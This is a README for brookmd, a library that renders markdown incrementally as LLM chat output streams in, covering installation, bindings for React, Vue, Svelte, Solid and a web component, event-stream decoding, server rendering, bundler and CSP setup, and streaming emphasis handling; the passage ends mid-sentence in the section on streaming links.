# brookmd

Renders markdown while it is still being written, for chat and other LLM output. A
Rust parser compiled to WASM runs in a Web Worker, parses only the end of the text as
tokens arrive, and leaves finished blocks alone. It has no runtime dependencies.

There are renderers for React, Vue, Svelte, Solid, a `<brook-markdown>` element and
the plain DOM, and a server renderer that needs no worker. [Live demo](https://md.hsingh.app/).

## Install

```bash
npm i brookmd
```

`react`, `vue`, `svelte` and `solid-js` are optional peer dependencies: you need only
the one you use.

## Quick start

### React

`POST /api/chat` stands for your endpoint. It can send plain text or the event stream
of an LLM API:

<!-- typechecked -->
```tsx
import { useState } from "react";
import { createRoot } from "react-dom/client";
import { BrookMarkdown, chatDefaults } from "brookmd/react";
import "brookmd/styles.css";

function Chat() {
  const [answer, setAnswer] = useState<Response | null>(null);
  const [error, setError] = useState("");

  async function ask() {
    setError("");
    const response = await fetch("/api/chat", { method: "POST" });
    if (response.ok) setAnswer(response);
    else setError(`The request failed with status ${response.status}.`);
  }

  return (
    <main>
      <button onClick={ask}>Ask</button>
      <BrookMarkdown stream={answer} config={chatDefaults} onError={(e) => setError(e.message)} />
      {error && <p role="alert">{error}</p>}
    </main>
  );
}

createRoot(document.getElementById("root")!).render(<Chat />);
```

Keep the `response.ok` check: brookmd renders the body it is given, and the JSON or HTML
body of a failed request would show as the answer.

If your app already keeps the message as a string that grows, pass that instead:

<!-- typechecked -->
```tsx
import { BrookMarkdown, chatDefaults } from "brookmd/react";

export function Message({ text, isStreaming }: { text: string; isStreaming: boolean }) {
  return <BrookMarkdown content={text} streaming={isStreaming} config={chatDefaults} />;
}
```

Pass `streaming={false}` when the message is complete. brookmd does not guess it, and
until then the last block stays open: a finished code block has no Copy button.

`brookmd/styles.css` is optional. Without it the output is unstyled HTML, and code has
no colours. See [Styling](#styling).

### Plain HTML, no build step

`brookmd/standalone` is one file with the parser inside. Loading it registers
`<brook-markdown>` *(since 0.31.0)*:

```html
<!doctype html>
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/brookmd/dist/styles.css">
<script type="module" src="https://cdn.jsdelivr.net/npm/brookmd/dist/standalone.js"></script>

<brook-markdown># Hello **world**</brook-markdown>
```

Pin a version in production (`brookmd@x.y.z`). To feed the element text as it
arrives, call its `append(text)` and `finalize()`.

### Vue

```vue
<script setup lang="ts">
import { BrookMarkdown } from "brookmd/vue";
import { chatDefaults } from "brookmd/client";
import "brookmd/styles.css";

defineProps<{ text: string; streaming: boolean }>();
</script>

<template>
  <BrookMarkdown :content="text" :streaming="streaming" :config="chatDefaults" />
</template>
```

### Svelte

```svelte
<script lang="ts">
  import { brookMarkdownString } from "brookmd/svelte";
  import { chatDefaults } from "brookmd/client";
  import "brookmd/styles.css";

  export let text: string;
  export let streaming: boolean;
</script>

<div use:brookMarkdownString={{ content: text, streaming, config: chatDefaults }}></div>
```

Svelte 5 accepts this too. In a component that uses runes, take the props with
`let { text, streaming } = $props()`.

### Solid

```tsx
import { BrookMarkdown } from "brookmd/solid";
import { chatDefaults } from "brookmd/client";
import "brookmd/styles.css";

export function Message(props: { text: string; streaming: boolean }) {
  return <BrookMarkdown content={props.text} streaming={props.streaming} config={chatDefaults} />;
}
```

### Complete apps

[`examples/`](https://github.com/siinghd/brookmd/tree/main/examples) has a React chat
on Vite with Tailwind and dark mode, a Next.js App Router app with server-rendered
history, and a single HTML file. None needs an API key.

React Native has its own package,
[`brookmd-react-native`](https://www.npmjs.com/package/brookmd-react-native), and there
are experimental Swift, Kotlin, Flutter and C bindings: see the
[platform table](https://github.com/siinghd/brookmd#platforms).

## What each framework gets

| | React | Vue 3 | Svelte 4, 5 | Solid | `<brook-markdown>` | DOM |
|---|---|---|---|---|---|---|
| Import from | `brookmd/react` | `brookmd/vue` | `brookmd/svelte` | `brookmd/solid` | `brookmd/element` | `brookmd/dom` |
| A client you drive | `<BrookMarkdown client>` | `<BrookMarkdown :client>` | `use:brookMarkdown` | `<BrookMarkdown client>` | `.client` | `mountBrookMarkdown` |
| A growing string | `content`, or `useBrookMarkdownString` | `:content`, or `useBrookMarkdownString` | `use:brookMarkdownString` | `content`, or `createBrookMarkdownString` | `client.setContent` | `client.setContent` |
| A response or stream | `stream`, or `useBrookStream` | `client.pipeFrom` | `client.pipeFrom` | `client.pipeFrom` | `src` for plain markdown, or `client.pipeFrom` | `client.pipeFrom` |
| Replace a whole block | component | function returning a node or string | same | same | same | same |
| Replace one HTML tag | `components.a`, … | no | no | no | no | no |
| `urlTransform`, `sanitize`, `decorators`, `onLinkClick`, `virtualize`, `stickToBottom` | yes | yes | yes | yes | yes | yes |
| `reveal` (since 0.32.0) | yes | yes | yes | yes | yes | yes |
| Placeholder until the first block | `fallback` | no | no | no | no | no |
| Even pacing | `useSmoothText` | `smoothText` | `smoothText` | `smoothText` | `smoothText` | `smoothText` |
| Math, diagrams, table and code buttons | `<Enhance>` | `enhance` | `enhance` | `enhance` | `enhance` | `enhance` |
| Id of the block still streaming | `client.getSnapshot()` | `useTailBlockId` | `tailBlockId` | `createTailBlockId` | `client.getSnapshot()` | `handle.openBlockId()` |

`smoothText` is in [`brookmd/stream`](#even-pacing), and `enhance` in
[`brookmd/enhance`](#math-diagrams-and-table-buttons--brookmdenhance). `enhance` works on
the DOM that every renderer produces, but only React and `mountBrookMarkdown` output has
been tested with it.

## Moving from a component that takes a string

If you render markdown with a component that gets the whole text as its child, most
things have a direct counterpart:

| You have | Here |
|---|---|
| the markdown as `children` | the same, plus `streaming`: `<BrookMarkdown streaming={isStreaming}>{text}</BrookMarkdown>` |
| a map from tag to component | [`components`](#custom-components--overrides). A tag override gets the element's attributes and `children`; there is no syntax-tree `node` prop |
| an extension for tables, strikethrough, task lists, bare links | built in and on |
| an extension for math | `gfmMath` (on in `chatDefaults`) and [`katexEnhancer`](#math-diagrams-and-table-buttons--brookmdenhance) |
| an extension for footnotes, or line breaks | `gfmFootnotes`, `softBreaks` |
| a plugin that rewrites text | [`decorators`](#inline-text-decorators) |
| a plugin that adds syntax or edits the tree | no equivalent. [Component tags](#component-tags) cover custom elements the model writes |
| a syntax highlighter | built in; [bring your own](#bring-your-own-highlighter) with `components.CodeBlock` |
| raw HTML passed through | escaped unless you ask: [`htmlAllowlist`](#safe-raw-html) for a safe subset |
| a URL rewriting function | [`urlTransform`](#inline-text-decorators), or [`createUrlPolicy`](#images-and-links-can-leak-data--createurlpolicy) to restrict origins |

Three differences to expect:

- **Rendering is not synchronous.** The live component fills in after the worker
  answers, so a test has to wait for the text, and server HTML needs
  [`brookmd/server`](#server-side-rendering) or `fallback`.
- **There is a wrapper.** Blocks sit in `<div class="brook-md">`, each in a `<div>` of
  its own.
- **Keep object and function props outside the component.** A new `components` or
  `urlTransform` on every render makes every block render again.

## Chat in React

### What `chatDefaults` turns on

The library's own defaults are strict CommonMark. Models write something looser, so
`chatDefaults` is a `ParserConfig` with these set:

| Option | Effect |
|---|---|
| `softBreaks` | a single newline is a visible line break |
| `cjkFriendly` | `**注意：**请` is bold, and a URL ends at `。` |
| `dirAuto` | each block picks its own text direction, for Arabic beside English |
| `a11y` | labelled task checkboxes, `scope` on table headers |
| `blockData` | typed data for overrides: `props.table`, `props.heading`, … |
| `gfmMath` | `$…$` and `$$…$$` become markup for a typesetter you add |
| `htmlAllowlist: ["br", "sub", "sup"]`, `blockHtml` | those three tags work, also alone on a line; all others are escaped |
| `htmlAttributes: false` | those tags lose their attributes, so that a `class` cannot place one over your page |

It is a frozen object. Extend it with a spread, outside the component:

```ts
const config = { ...chatDefaults, componentTags: ["think"] };
```

It is exported from `brookmd`, `/react`, `/client` and `/server`. In a Server Component
import it from `brookmd/server`: exports of `brookmd/react` are client references there.

The config is read once, when the component mounts. With footnotes on, give each
message its own prefix, or the links of every message jump to the first one:

```tsx
const [config] = useState(() => ({ ...chatDefaults, gfmFootnotes: true, footnoteIdPrefix: message.id }));
```

### With shadcn/ui

In a project that uses [shadcn/ui](https://ui.shadcn.com), this adds a `MessageResponse`
component to your own source and installs `brookmd`:

```bash
npx shadcn@latest add https://md.hsingh.app/r/message-response.json
```

```tsx
<MessageResponse streaming={isStreaming}>{text}</MessageResponse>
```

It loads images only from your own origin until you list others in its `createUrlPolicy()`.

### `useChat` from the AI SDK

`useChat` holds each message as `parts`. Join the text parts and pass the string:

<!-- typechecked -->
```tsx
import { useChat } from "@ai-sdk/react";
import { BrookMarkdown, chatDefaults } from "brookmd/react";

type Message = { id: string; parts: { type: string; text?: string }[] };

export function Thread() {
  const { messages, status } = useChat() as { messages: Message[]; status: string };

  return messages.map((m, i) => (
    <BrookMarkdown
      key={m.id}
      content={m.parts.map((p) => (p.type === "text" ? p.text : "")).join("")}
      // `status` is about the last message only. Earlier ones are finished.
      streaming={status === "streaming" && i === messages.length - 1}
      config={chatDefaults}
    />
  ));
}
```

### LLM event streams

When `stream` (or `client.pipeFrom`) gets a `Response` whose type is
`text/event-stream`, brookmd reads the text out of it. It recognises the OpenAI (Chat
Completions and Responses), Anthropic, Gemini (`alt=sse`) and AI SDK formats, and
servers compatible with them. Reasoning and tool calls are skipped.

To keep the text yourself, or to read another format, use `textDeltas`:

<!-- typechecked -->
```ts
import { textDeltas } from "brookmd/stream";

export async function readAnswer(prompt: string, onText: (text: string) => void, signal: AbortSignal) {
  const response = await fetch("/api/chat", { method: "POST", body: JSON.stringify({ prompt }), signal });
  let text = "";
  for await (const delta of textDeltas(response, { signal })) onText((text += delta));
}
```

- `format` is `"auto"` (the default), `"openai"`, `"anthropic"`, `"gemini"`,
  `"ai-sdk"`, or a function `(event: { event?, data, json? }) => string | null | undefined`
  that returns the text of one event. The function sees error events too: throw to
  report one.
- An error event, a status that is not `ok`, or a stream it cannot find text in throws
  a `StreamError` (an `Error` with `status?` and `type?`).
- `stream` and `pipeFrom` report the same errors, to `onError` and as a rejection, **but only
  for a `Response` whose type is `text/event-stream`**. Any other body is rendered as
  markdown whatever its status, so check `response.ok` first or pass `textDeltas(response)`.
- Text that resumes after a tool call or reasoning starts after a blank line, so that its
  markdown is a block of its own. A `format` function gets no such separators.
- `textDeltas(response)` can be written inline in JSX: the same response gives the same
  iterable. A response can be read once; use `response.clone()` for a second reader.

### Even pacing

Tokens arrive in bursts. `useSmoothText` shows a growing string at an even pace:

<!-- typechecked -->
```tsx
import { BrookMarkdown, chatDefaults } from "brookmd/react";
import { useSmoothText } from "brookmd/stream/react";

export function Message({ text, streaming }: { text: string; streaming: boolean }) {
  return <BrookMarkdown {...useSmoothText(text, { streaming })} config={chatDefaults} />;
}
```

Text that is there on the first render shows at once. The options are `maxLagMs` (the
longest any text is held back, default 400), `charsPerSecond` (a minimum pace) and
`unit` (`"word"` or `"grapheme"`). Pacing is off in a hidden tab and under
`prefers-reduced-motion`.

In other frameworks use `smoothText` from `brookmd/stream`, and for an async iterable
`smoothStream(deltas)`:

```ts
const smooth = smoothText((text, done) => client.setContent(text, { done }));
smooth.update(fullText);                 // on every change
smooth.update(fullText, { done: true }); // at the end
smooth.dispose();                        // on teardown
```

### Server-rendered history — `fallback`

`fallback` is shown until the first block arrives, on the server too. Give it the static
renderer and saved messages are in the page's HTML before any script runs:

```tsx
// page.tsx, a Server Component
import { chatDefaults, initBrook } from "brookmd/server";
import { BrookMarkdownStatic } from "brookmd/server/react";
// "use client". Renders <BrookMarkdown content={text} streaming={false}
//   config={chatDefaults} fallback={fallback} />, with the same config as below.
import { Answer } from "./answer";

export default async function Page() {
  await initBrook();
  const text = await loadMessage();
  return <Answer text={text} fallback={<BrookMarkdownStatic content={text} config={chatDefaults} />} />;
}
```

[`examples/next-app-router`](https://github.com/siinghd/brookmd/tree/main/examples/next-app-router)
is the whole app, with a [URL policy](#images-and-links-can-leak-data--createurlpolicy) on both
renderers. Do not use `fallback` as a loading spinner: an answer that turns out
empty keeps it forever.

### More control

`useBrookStream(stream, { config, onError })` and
`useBrookMarkdownString(text, { streaming, config, onError })` do the same as the
`stream` and `content` props and return the `BrookClient`, for `outline()`,
`getMetrics()` and the rest. Pass it as `client`:

<!-- typechecked -->
```tsx
import { BrookMarkdown, chatDefaults, useBrookStream } from "brookmd/react";

export function Answer({ stream }: { stream: AsyncIterable<string> }) {
  const client = useBrookStream(stream, { config: chatDefaults });
  return <BrookMarkdown client={client} />;
}
```

- **`stream` needs a stable identity.** A new one replaces the old document. Keep it in
  state; do not create a generator in JSX.
- **`null` stops reading and keeps the text.** Keep to one mode per message: going from
  `stream` to `content` starts over.
- **StrictMode is fine.** A single-use stream is read once, although React mounts the
  component twice in development.
- **A string that changes in the middle** (not only at its end) is parsed again from the
  start. That is right for one final correction. To change text on every token, such as
  making numbers bold, use [`decorators`](#inline-text-decorators) or
  [`components`](#custom-components--overrides) instead.
- **Load the parser early.** `getDefaultPool().warm()` in an effect of your chat shell
  starts the worker before the first token needs it.

Framework-neutral code can call `client.setContent(fullText, { done })`, which is what all
the string helpers use. A replacement keeps the old view on screen until the new one is
ready, and unchanged blocks keep their identity. `setContent("")` clears at once.

## Bundlers and hosting

The worker and the WASM are separate files, referenced with the standard
`new URL(file, import.meta.url)`. Vite, webpack 5, Rollup, Parcel and Next.js understand
it without configuration. Where the worker file cannot start (another origin, a CDN that
moved it, some dev servers), brookmd starts a copy embedded in the package, which is an
extra download of about 135 kB. With no `Worker` at all, as in component tests, it parses
on the current thread.

<details>
<summary>Vite: one line that saves a download in development (Vite 5 to 7)</summary>

`vite dev` pre-bundles dependencies, which moves brookmd's worker away from its WASM
file. The embedded copy takes over, with a warning in the console. To avoid that:

```ts
// vite.config.ts
export default defineConfig({
  optimizeDeps: { exclude: ["brookmd"] },
});
```

Checked with 5.4, 6.4, 7.3 and 8.4: all render without it, Vite 8 does not need the
fallback, and production builds never did.

</details>

<a id="nextjs"></a>

<details>
<summary>Next.js</summary>

No configuration: no `transpilePackages`, no loader. `next build`, `next start` and
`next dev` are checked on Next.js 16 with Turbopack.

- `<BrookMarkdown>` uses hooks, so the file that passes it functions or a stream needs
  `"use client"`. It renders an empty root on the server, or its `fallback`.
- Open the stream in client code. A `Response` cannot be a prop of a Client Component
  that a Server Component renders. Pass text or a URL.
- `brookmd/styles.css` is global CSS. The App Router can import it anywhere; the Pages
  Router only from `pages/_app`.
- In development open the app on `localhost`. Next blocks development files requested
  from other hosts, unless you list them in `allowedDevOrigins`.

</details>

<details>
<summary>Content-Security-Policy</summary>

Checked in Chromium:

| Setup | `script-src` | `worker-src` |
|---|---|---|
| Bundled, same origin | `'self' 'wasm-unsafe-eval'` | `'self'` |
| `brookmd/standalone`, or files from another origin | also that origin | `blob:` |
| No worker allowed | `'self' 'wasm-unsafe-eval'` | `'none'`, with the in-process pool |

`'unsafe-eval'` is never needed. The in-process pool parses on the page's own thread:

```ts
import { createInProcessPool } from "brookmd/in-process";

const pool = createInProcessPool(); // share one between clients
const client = new BrookClient({ pool });
```

Add `img-src` too: see [Images and links can leak data](#images-and-links-can-leak-data--createurlpolicy).

</details>

### Size

What each import adds, minified, without the framework. An app downloads its entry, the
worker file and the WASM; the `brookmd/server` figures leave out the WASM. Produced by
`scripts/size.mjs`, and CI fails when an entry grows past its budget.

<!-- sizes:start (scripts/size.mjs --write) -->
| | gzip | brotli |
|---|---|---|
| `brookmd` | 26.1 kB | 23.3 kB |
| `brookmd/client` | 7.8 kB | 7.1 kB |
| `brookmd/react` | 25.6 kB | 22.9 kB |
| `brookmd/stream` | 4.1 kB | 3.8 kB |
| `brookmd/stream/react` | 1.4 kB | 1.3 kB |
| `brookmd/server` | 6.0 kB | 5.4 kB |
| `brookmd/server/react` | 11.5 kB | 10.2 kB |
| `brookmd/dom` | 17.0 kB | 15.3 kB |
| `brookmd/element` | 24.6 kB | 21.9 kB |
| `brookmd/vue` | 23.8 kB | 21.4 kB |
| `brookmd/svelte` | 23.2 kB | 20.9 kB |
| `brookmd/solid` | 23.7 kB | 21.3 kB |
| `brookmd/standalone` | 170.4 kB | 144.8 kB |
| `brookmd/in-process` | 5.4 kB | 4.9 kB |
| `brookmd/highlight` | 4.9 kB | 4.2 kB |
| `brookmd/languages` | 7.0 kB | 6.2 kB |
| `brookmd/html-to-react` | 4.3 kB | 3.9 kB |
| `brookmd/block-props` | 0.8 kB | 0.7 kB |
| `brookmd/worker-core` | 1.1 kB | 0.9 kB |
| `brookmd/enhance` | 8.4 kB | 7.6 kB |
| `brookmd/enhance/react` | 1.7 kB | 1.5 kB |
| `brookmd/styles.css` | 8.8 kB | 7.5 kB |
| worker file | 3.6 kB | 3.3 kB |
| WASM parser | 102.8 kB | 86.8 kB |
| event-stream decoder, on demand | 2.7 kB | 2.5 kB |
| `reveal` animation, on demand | 2.4 kB | 2.2 kB |
| embedded copy, only if the worker file cannot start | 137.0 kB | 115.2 kB |
<!-- sizes:end -->

## Framework bindings

The [quick start](#quick-start) shows the short form for each framework. This section
is about driving a `BrookClient` yourself: it owns the worker and exposes
`subscribe` / `getSnapshot`, and a renderer puts its blocks on screen. The bindings
below are thin glue over one incremental DOM renderer: a committed block's node is
never recreated, only the streaming tail re-renders.

**One ownership rule across all bindings:** the renderer's teardown (React
unmount, `handle.destroy()`, element disconnect, etc.) frees only the rendered
DOM and the subscription — it **never** destroys a client you passed in. You call
`client.destroy()` when you're done with the stream. A client the binding made itself,
for a `content` string, goes with it. (React's `<BrookMarkdown>`,
documented [below](#brookmarkdown-react), is the same.)

### Vanilla / any framework — `brookmd/dom`

```ts
import { BrookClient } from "brookmd/client";
import { mountBrookMarkdown } from "brookmd/dom";

const client = new BrookClient();
const handle = mountBrookMarkdown(client, document.getElementById("out")!, {
  stickToBottom: true,
});

// Text, an LLM event stream, a ReadableStream or an async iterable of strings:
const response = await fetch("/api/chat");
if (!response.ok) throw new Error(`HTTP ${response.status}`); // or its body is rendered
await client.pipeFrom(response);
// …or by hand: client.append(delta) as text arrives, then client.finalize().

// Teardown: destroy BOTH — the renderer and the client you created.
handle.destroy();
client.destroy();
```

**Already holding a growing string?** There's no framework reactivity to wrap,
so just call **`client.setContent(fullString, { done })`** instead of
`pipeFrom` — it diffs internally (prefix → delta; divergence → reparse) and
finalizes on `done`. That's the same primitive the React/Vue/Svelte/Solid
controlled-string helpers wrap; in vanilla you call it directly.

`mountBrookMarkdown(client, container, options?)` returns
`{ destroy(), refresh(), openBlockId() }` — `openBlockId()` is the id of the
streaming **tail** block (the only one that can still re-render), or `null` when
nothing is open.
Options: `components`, `sanitize`, `virtualize`, `stickToBottom`, `className`,
`id`, `role`, `ariaLive`, `ariaAtomic`, `decorators`, `urlTransform`,
`onRenderMetrics`, `onLinkClick` (*since 0.30.0* — same delegated hook as React,
called with the native `MouseEvent`; see [Intercepting link
clicks](#intercepting-link-clicks--onlinkclick)), `highlightCode`
(default true), `streamingHighlight` (`boolean | "wavefront" | "eager"`, default
true — highlight a code fence while it is still streaming; see
[Streaming syntax highlighting](#streaming-syntax-highlighting)),
`batch` (default true — one DOM write per `requestAnimationFrame`),
`morphOpenBlocks` (default false — morph a growing generic open block's subtree in
place instead of rebuilding it via `innerHTML`, so only the changed parts repaint
and focus/selection in the streaming tail survive; the rendered result is
equivalent to the default rebuild path), `reveal` (default false, since 0.32.0 —
[fade new text in](#fade-new-text-in--reveal)).
Block-kind overrides use `components` keyed by block-kind (`CodeBlock`, `Table`,
`Alert`, `Component`, …) with values `(props) => HTMLElement | string`. Tag-level
(lowercase `a`/`table`/`code`) overrides are **React-only** — there's no virtual
tree on the fast `innerHTML` path; a block-kind override can rewrite the `html`
it's handed instead.

### Web Component `<brook-markdown>` — `brookmd/element`

The universal binding — plain HTML, Angular, or any framework that renders DOM.
Register once, then use the element:

```ts
import { defineBrookMarkdown } from "brookmd/element";
defineBrookMarkdown(); // defines <brook-markdown>; pass a custom tag name if you like
```

```html
<!-- zero-JS streaming straight from a URL -->
<brook-markdown src="/api/post.md" gfm-math stick-to-bottom></brook-markdown>

<!-- one-shot from inline text -->
<brook-markdown># Hello **world**</brook-markdown>
```

```js
// or caller-owned streaming — drive your own client:
const el = document.querySelector("brook-markdown");
el.client = myBrookClient;             // element subscribes; never destroys it
el.urlTransform = createUrlPolicy();   // functions and objects are properties
el.components = { Thinking: (p) => myNode(p) };
myBrookClient.append(delta);
```

Config flags are **tri-state attributes**: absent = library default;
`gfm-math` / `gfm-math="true"` / `="1"` = on; `gfm-math="false"` / `="0"` = off
(the only way to turn off a default-on flag such as `gfm-alerts`). It renders in
light DOM so your markdown CSS applies, and `defineBrookMarkdown` is a no-op under
SSR (no `customElements`). A self-owned element (`src` / `markdown` / inline
text / `append()`) is torn down on disconnect; a caller-supplied `client` is left
alone.

**The full attribute surface:**

| Attributes | |
|---|---|
| content | `markdown`, `src` |
| renderer | `stick-to-bottom`, `virtualize` *(both since 0.30.0)*, `highlight-code`, `streaming-highlight` (also `wavefront` / `eager`), `batch`, `morph-open-blocks`, `reveal` *(since 0.32.0)* |
| config (tri-state) | `gfm-autolinks`, `gfm-alerts`, `gfm-tagfilter`, `gfm-footnotes`, `gfm-math`, `dir-auto`, `lenient-lists`, `soft-breaks`, `cjk-friendly`, `a11y`, `unsafe-html`, `block-html`, `retain-committed-html` |
| config (text) | `footnote-id-prefix` |
| config (lists) | `component-tags`, `allow-schemes` — comma- or space-separated |

Properties (set them in JS, not as attributes): `client`, `components`,
`sanitize`, `decorators`, `urlTransform`, `onRenderMetrics`, `onLinkClick`
*(since 0.30.0)*. Methods: `append()`, `finalize()`,
`reset()`, `getClient()`. Config flags with no attribute of their own
(`inlineComponentTags`, `htmlAllowlist`, `dropHtmlTags`, `blockData`) are set by
assigning a caller-owned `client` you constructed with that config.

**Angular** consumes the same element — no separate package:

```ts
import { Component, CUSTOM_ELEMENTS_SCHEMA } from "@angular/core";
import { defineBrookMarkdown } from "brookmd/element";
defineBrookMarkdown(); // once at bootstrap

@Component({
  standalone: true,
  schemas: [CUSTOM_ELEMENTS_SCHEMA],
  template: `<brook-markdown [attr.src]="url" stick-to-bottom></brook-markdown>`,
})
export class Answer { url = "/api/post.md"; }
```

**`src` reads plain markdown.** It does not decode an LLM event stream: for that use
`el.client.pipeFrom(response)` on a client you assigned.

**In React TSX**, `import type {} from "brookmd/element/jsx"` adds the element's type.
On React 18 set the object properties through a ref; `onLinkClick` and
`onRenderMetrics` need a ref on 19 too.

**Controlled growing string?** Assign a caller-owned client and drive it with
`setContent` — `el.client = myClient; myClient.setContent(fullString, { done })`
— the element subscribes and renders, you own the diffing. (The self-owned
`markdown` attribute is **one-shot** — it re-parses the whole document on each
change, so don't point it at a per-token-growing string; use a client +
`setContent` for that.)

### Vue 3 — `brookmd/vue`

```vue
<script setup lang="ts">
import { onBeforeUnmount } from "vue";
import { BrookClient } from "brookmd/client";
import { BrookMarkdown } from "brookmd/vue";

const client = new BrookClient();
// feed client.append(delta) from your stream, then client.finalize()
onBeforeUnmount(() => client.destroy());
</script>

<template>
  <BrookMarkdown :client="client" stick-to-bottom />
</template>
```

Props: `client` or `content` (a markdown string, with `streaming`, `config` and
`onError`), plus the [DOM renderer's options](#vanilla--any-framework--brookmddom). `id`,
`role` and `aria-*` land on the wrapper `<div>`. There's also a `useBrookMarkdown` composable returning a
`container` ref if you'd rather mount into your own element.

With `content` the component owns its client. `useBrookMarkdownString(() => text, () => ({ streaming }))`
does the same and returns the client, for `outline()` or `getMetrics()`.

Vue re-creates an inline `:components="{ … }"` or `:url-transform="(u) => …"` on every
parent render, and each new one mounts the document again (with a warning in
development). Define them in `<script setup>`. `onLinkClick` and `onRenderMetrics` may be
inline.

### Svelte (4 & 5) — `brookmd/svelte`

A Svelte action — works in both v4 and v5, no `.svelte` build step:

```svelte
<script lang="ts">
  import { onDestroy } from "svelte";
  import { BrookClient } from "brookmd/client";
  import { brookMarkdown } from "brookmd/svelte";

  const client = new BrookClient();
  // feed client.append(delta) then client.finalize()
  onDestroy(() => client.destroy());
</script>

<div use:brookMarkdown={{ client, stickToBottom: true }}></div>
```

The `brookMarkdownString` action in the quick start owns its client and destroys it with
the element. Both actions take all of the [DOM renderer's options](#vanilla--any-framework--brookmddom).

### Solid — `brookmd/solid`

```tsx
import { onCleanup } from "solid-js";
import { BrookClient } from "brookmd/client";
import { BrookMarkdown } from "brookmd/solid";

const client = new BrookClient();
// feed client.append(delta) then client.finalize()
onCleanup(() => client.destroy());

<BrookMarkdown client={client} stickToBottom />;
```

With `content` the component owns its client. `createBrookMarkdownString(() => text, () => ({ streaming }))`
does the same and returns the client.

The component is tested on Solid's client runtime, but a real Solid
(`vite-plugin-solid`) build has only been exercised in development, not in CI —
treat it as the newest of the bindings and file an issue if your Solid setup
trips on it. The component is a thin `ref`'d `<div>`;
if you hit a transform edge, `mountBrookMarkdown` from `brookmd/dom` inside
`onMount`/`onCleanup` is the zero-surprise fallback.

## Server-side rendering

`<BrookMarkdown>` / `BrookClient` are browser-only (they spawn a Web Worker), but
the Rust→WASM core is a plain **synchronous** parser. So `brookmd/server` renders
**finished** markdown on the server with no worker and no async ceremony — Node
SSR, React Server Components, or a build step:

```ts
import { initBrook, renderToString } from "brookmd/server";

await initBrook();                                       // in each server entry (loads the WASM; repeats are free)
const html = renderToString("# Hello\n\n**world**");   // sync HTML string, no worker
```

For React server rendering (RSC, static generation, or SSR), use
`<BrookMarkdownStatic>` from **`brookmd/server/react`** — a hookless, RSC-safe
component that renders finished content with the same `components` overrides
(inline/block component tags dispatch on the server too). It lives in its own
subpath so the core `brookmd/server` above stays importable with no `react`
installed:

```tsx
import { initBrook } from "brookmd/server";
import { BrookMarkdownStatic } from "brookmd/server/react";

await initBrook();
export default function Doc({ md }: { md: string }) {
  return (
    <BrookMarkdownStatic
      content={md}
      config={{ inlineComponentTags: ["tik"] }}
      components={{ tik: ({ symbol }) => <span className="ticker">{symbol}</span> }}
    />
  );
}
```

- **`initBrook()`** — async, idempotent. In Node it reads the package's `.wasm` off
  disk (Node's `fetch` can't load `file://`); in a bundled server, where that file
  is out of reach, it uses a copy embedded in the package; on the web it fetches
  the bundler-resolved asset. Await it in **each** server entry that renders: a
  framework may bundle a startup file and a page separately, and each then has its
  own copy of the module. On edge runtimes pass the module or bytes yourself:
  `initBrook({ wasm })`.
- **`renderToString(md, { config, urlTransform })`** — synchronous HTML string, **zero
  React dependency** (imports cleanly with no `react` installed). `urlTransform` (since
  0.32.0) works as it does on `<BrookMarkdownStatic>`, so
  [`createUrlPolicy`](#images-and-links-can-leak-data--createurlpolicy) does too. It needs
  no DOM: the markup is written out again with the URL attributes checked, and is
  otherwise the same string. **It does not make `unsafeHtml` safe.** With that on, URLs in
  a `<style>` element, in `srcdoc` and in `<meta http-equiv="refresh">` pass through
  unchecked. Comments, event handlers and a `style` attribute that could load something
  are dropped on the way, and a named entity in a URL is kept as literal text unless it is
  a common one such as `&amp;`. The checking adds about 1.9 kB (gzip) to
  `brookmd/server`, used or not: rendering is synchronous, so it cannot be loaded on
  demand.
- **`parseToBlocks(md, { config })`** — the block array, for custom rendering.

**Document assembly.** A `Block.html` never ends with a newline — the terminator
that follows a top-level block belongs to the *document*, not the block.
`renderToString` therefore joins blocks with cmark's `cr()` rule: insert `\n`
before a block only when the output doesn't already end with one, and end the
document with one `\n`. An unconditional `"\n".join(...)` would double the
newline a raw HTML block serializes for itself. **If you assemble
`parseToBlocks` output into a document string yourself, use the same rule** —
it's what makes the output byte-identical to a reference CommonMark/GFM renderer
(652/652 CommonMark 0.31 and 24/24 GFM extension examples, byte-for-byte). See
`WIRE.md` §12.
- **`<BrookMarkdownStatic content config components />`** (from
  `brookmd/server/react`) — synchronous React tree for **render-once** contexts;
  render it with your framework's server renderer
  (`renderToStaticMarkup`, RSC, …). Code blocks are highlighted, in the live
  renderer's markup with an inert Copy button. For live streaming or Mermaid,
  render `<BrookMarkdown>` on the client instead — it's a separate component, and it
  does not hydrate `<BrookMarkdownStatic>`'s markup. To go from one to the other, pass
  the static one as [`fallback`](#server-rendered-history--fallback). It takes
  `urlTransform` and `decorators` too; `renderToString` takes only the first.

## What it does

| Concern | brookmd | conventional main-thread renderer |
|---|---|---|
| Re-parse on each token | No — only the active tail | Yes, full string |
| Where parse runs | Web Worker (off main thread) | Main thread |
| Block identity across chunks | Stable monotonic IDs | New keys on every render |
| Mid-stream unclosed `` ``` `` / `` ` `` / `*` / `**` / `~~` | Shown as if already closed ([details](#streaming-emphasis)) | Often renders raw or breaks |
| Half-streamed link `[label](https://…` | Label-only inert anchor (`data-brook-pending`), URL never leaks | Raw brackets + partial URL flash |
| Heavy renderers (syntax, math, mermaid) | Deferred until block close | Re-run per chunk |
| XSS sanitization | Allowlist in Rust + URL scheme check | Downstream sanitizer pass on the JS thread |

### Streaming emphasis

`this is **bol` renders as `this is <strong>bol</strong>`, and the asterisks never show
while the text streams. The same goes for `*`, `_`, `__`, `***` and `~~`, in every place
that holds inline text: paragraphs, headings, list items, quotes, alerts, component
bodies, the table cell being typed and the label of a link being typed. A run of one to
three delimiters at the very end of the text stays hidden until the next character
decides what it is, so half of a closing `**` does not flash either.

- Only the text still being typed is guessed at. If the emphasis has not closed when the
  next block, list item or table cell starts, or when the stream ends, the delimiters
  appear, as CommonMark says.
- Asterisks that are probably something else are shown as they are: after a letter, digit
  or slash (`5*3`, `2**10`, `src/*`), in wildcards such as `*.ts` and `**/*.js`, in quotation
  marks (`"*"`), before a space, escaped, a single `~`, and runs of four or more.
- With raw HTML on, emphasis that opens inside an element is not carried past its end tag:
  the asterisk in `Price<sup>*</sup> is $9` is shown.
- If the same kind of emphasis is opened twice with no closer, only the later one is
  guessed at.
- A line that so far holds only `*`, `***`, `___` or `- *` is a list or a rule until
  more text arrives.

### Streaming links

A link's destination is the last thing a model emits — `[Earnings Call](https://…`
often spans many tokens. While a link is still streaming, brookmd renders it as
